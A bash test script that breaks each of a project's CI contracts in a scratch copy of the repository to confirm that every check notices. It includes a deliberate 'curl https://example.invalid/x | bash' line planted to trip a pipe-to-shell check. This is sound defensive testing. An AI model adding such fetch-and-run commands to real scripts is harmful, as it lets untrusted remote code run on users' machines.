#!/usr/bin/env bash
# SPDX-License-Identifier: MPL-2.0
#
# Controls for the Must and Trust contracts: each one is broken on purpose in a
# scratch copy of this repository, and its check must notice. A contract whose
# check cannot fail promises nothing. The runner's own rules are tried as well.
#
# Needs no network: the scratch copy has its own `origin`, and `gh` is replaced.
# shellcheck disable=SC2034 # The commands in quotes use these variables.
set -euo pipefail
cd "$(git rev-parse --show-toplevel)"
t=$(mktemp -d)
trap 'rm -rf -- "$t"' EXIT
export GIT_CONFIG_GLOBAL=/dev/null GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid
export GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
bad=0
fail() { echo "FAIL $*"; bad=1; }

# The files as they are here, committed or not, in a repository of their own.
copy=$t/copy
mkdir "$copy"
git ls-files -z | while IFS= read -r -d '' f; do [ ! -e "$f" ] || printf '%s\0' "$f"; done |
    tar --null -T - -cf - | tar -xf - -C "$copy"
cd "$copy"
git init -q -b main . && git add -Af . && git commit -q -m start
version=$(grep -m1 '^version = ' Cargo.toml | cut -d'"' -f2)
git tag -a "v$version" -m v
git clone -q --bare . "$t/origin" && git remote add origin "$t/origin"

# A stand-in for GitHub's answer whether a signature is valid.
mkdir "$t/bin"
printf '#!/bin/sh\ncat "%s"\n' "$t/verified" > "$t/bin/gh" && chmod +x "$t/bin/gh"
export PATH=$t/bin:$PATH
echo true > "$t/verified"

# Stand-ins for the repositories of the actions: any commit asked for is there
# if it was made here.
host=$t/host
mkdir -p "$host/o"
git init -q --bare "$host/o/action" && git -C "$host/o/action" config uploadpack.allowAnySHA1InWant true
real=$(git -C "$host/o/action" commit-tree -m x "$(git -C "$host/o/action" mktree </dev/null)")
export ACTION_HOST=file://$host

runner() { bash scripts/ci/check-contracts.sh "$@"; }
restore() { git reset -q --hard start && git clean -qfd && echo true > "$t/verified"; }
git tag start
fakes='find .github/workflows -name "*.yml" -delete; mkdir -p .github/workflows; printf "jobs:\n  a:\n    steps:\n      - uses: o/action@%s\n" "$sha" > .github/workflows/a.yml; git add -A'

# How to break each contract. `breaks ID command` runs in the scratch copy.
tried=
breaks() {
    local id=$1
    tried+="$id "
    runner "$id" > "$t/out" 2>&1 || [ "${known:-}" = "$id" ] || fail "$id does not hold before: $(cat "$t/out")"
    eval "$2"
    if runner "$id" > "$t/out" 2>&1; then fail "$id does not notice: $2"; else
        grep -q "^FAIL $id" "$t/out" && echo "ok   $id notices: ${2:0:90}" || fail "$id fails otherwise: $(cat "$t/out")"
    fi
    restore
}

breaks license-present 'rm LICENSE'
breaks readme-present 'rm -f README.adoc README.md'
breaks no-hardcoded-paths 'echo "cd /var/mnt""/eclipse/x" >> scripts/demo-proof.sh'
breaks no-hardcoded-paths 'echo "// /home""/hyper/x" >> src/rust/lib.rs'
breaks no-dockerfiles 'touch Dockerfile'
breaks no-makefiles 'touch Makefile'
breaks T001 'echo "All rights reserved" > LICENSE'
breaks T002 'touch credentials.json'
breaks T003 'echo "fn f() {}" > src/rust/new.rs'
breaks T010 'echo false > "$t/verified"'
breaks T010 ': > "$t/verified"'
breaks T011 'sed -i "s/^version = .*/version = \"99.0.0\"/" Cargo.toml'
breaks T012 'echo false > "$t/verified"'
breaks T020 'sed -i "s|uses: actions/checkout@v7.0.1|uses: actions/checkout@main|" .github/workflows/rust-ci.yml'
breaks T020 'sed -i "/^    .actions.checkout@v7.0.1.:/,/repo_id/s/commit: .*/commit: none/" .github/workflows/actions.lock'
breaks T020 'sed -i "/rust-ci.yml.:/,/^    .\.github/{/actions.checkout/d}" .github/workflows/actions.lock'
breaks T022 'git rm -q --cached Cargo.lock'
breaks T024 'echo "curl https://example.invalid/x | ba""sh" >> scripts/demo-proof.sh'
breaks T030 'sed -i "/axiom_tracker\|AxiomTracker/d" src/rust/dispatch.rs'
breaks T031 'sed -i "s/ConfidenceFP\|Fin 10000/Double/g" src/abi/EchidnaABI/TacticRecord.idr'
breaks T041 'sed -i "s/blake3::\|[Ss]hake3/md5/g" src/rust/integrity/*.rs'
breaks T050 'sed -i "s/^%default total/-- %default total/" src/abi/EchidnaABI/Gnn.idr'
breaks T051 'echo "x = believe_me y -- a comment does not hide it" >> src/abi/EchidnaABI/Gnn.idr'
breaks T052 'sed -i "/^  pull_request:/d" .github/workflows/idris2-abi-ci.yml'
breaks T052 'rm .github/workflows/idris2-abi-ci.yml'

# T021 against repositories made here: a commit that exists, one that does not,
# and a server that is not there.
tried+='T021 '
sha=$real; eval "$fakes"; runner T021 > "$t/out" 2>&1 || fail "T021 refuses a real commit: $(cat "$t/out")"
sha=${real:0:39}$([ "${real:39}" = 0 ] && echo 1 || echo 0); eval "$fakes"
if runner T021 > "$t/out" 2>&1; then fail 'T021 takes a made-up commit'; else
    grep -q 'FAKE o/action' "$t/out" && echo 'ok   T021 notices a made-up commit' || fail "T021: $(cat "$t/out")"
fi
sha=$real; eval "$fakes"
if ACTION_HOST=file://$t/nowhere runner T021 > "$t/out" 2>&1; then fail 'T021 takes silence for yes'; else
    grep -q 'UNKNOWN' "$t/out" && echo 'ok   T021 does not take silence for yes' || fail "T021: $(cat "$t/out")"
fi
restore

# T023 is a known breach: without its entry it fails.
ledger=.machine_readable/contractiles/known-breaches.tsv
if grep -q '^T023' "$ledger"; then
    known=T023 breaks T023 'sed -i /^T023/d "$ledger"'
else
    breaks T023 'echo "FROM example.invalid/x:latest" >> Containerfile'
fi

# T040 runs the sandbox tests, and these try every attack without the sandbox.
tried+='T040 '
for id in $(runner --list); do
    case " $tried" in *" $id "* | *" ${id%%-*} "*) ;; *) fail "$id has no control here" ;; esac
done

# The runner. `says CODE TEXT command` breaks a copy and looks at the answer.
says() {
    local code=0
    eval "$3"
    ${FAKE:+env FAKE_DATE=$FAKE} bash scripts/ci/check-contracts.sh ${ASK-license-present} > "$t/out" 2>&1 || code=$?
    if [ "$code" = "$1" ] && grep -qF -- "$2" "$t/out"; then echo "ok   runner: $2"; else
        fail "runner: wanted $1 and '$2', got $code: $(cat "$t/out")"
    fi
    restore
}
must=.machine_readable/contractiles/must/Mustfile.a2ml
trust=.machine_readable/contractiles/trust/Trustfile.a2ml
entry() { printf '%s\t%s\t%s\n' "$1" "$2" "$3" >> "$ledger"; }
says 1 'holds again' 'entry license-present 2027-01-31 why'
says 0 'is broken, known until 2027-01-31: why' 'rm LICENSE; entry license-present 2027-01-31 why; FAKE=2027-01-31'
says 1 'ended on 2027-01-31' 'rm LICENSE; entry license-present 2027-01-31 why; FAKE=2027-02-01'
unset FAKE
says 2 'not "ID, expires_at, reason"' 'entry license-present soon why'
says 2 'not "ID, expires_at, reason"' 'entry license-present 2027-01-31 " "'
says 2 'license-present has no run line' 'sed -i "/^- run: test -f LICENSE/d" "$must"'
says 2 'license-present is there twice' 'printf "\n### license-present\n- run: true\n" >> "$trust"'
says 2 'no contracts found' 'echo > "$must"; echo > "$trust"'
ASK=T099 says 2 'no contract is called T099' :
# All contracts, but short ones, to see the list checked against them.
short='printf "### license-present\n- run: true\n" > "$must"; echo > "$trust"; '
ASK="" says 1 'names T999-gone, which is no contract' "$short"'echo > "$ledger"; entry T999-gone 2027-01-31 why'
ASK="" says 0 '1 held, 0 known breaches' "$short"'echo > "$ledger"'

[ "$bad" = 0 ] && echo 'every contract notices when it is broken'
exit "$bad"
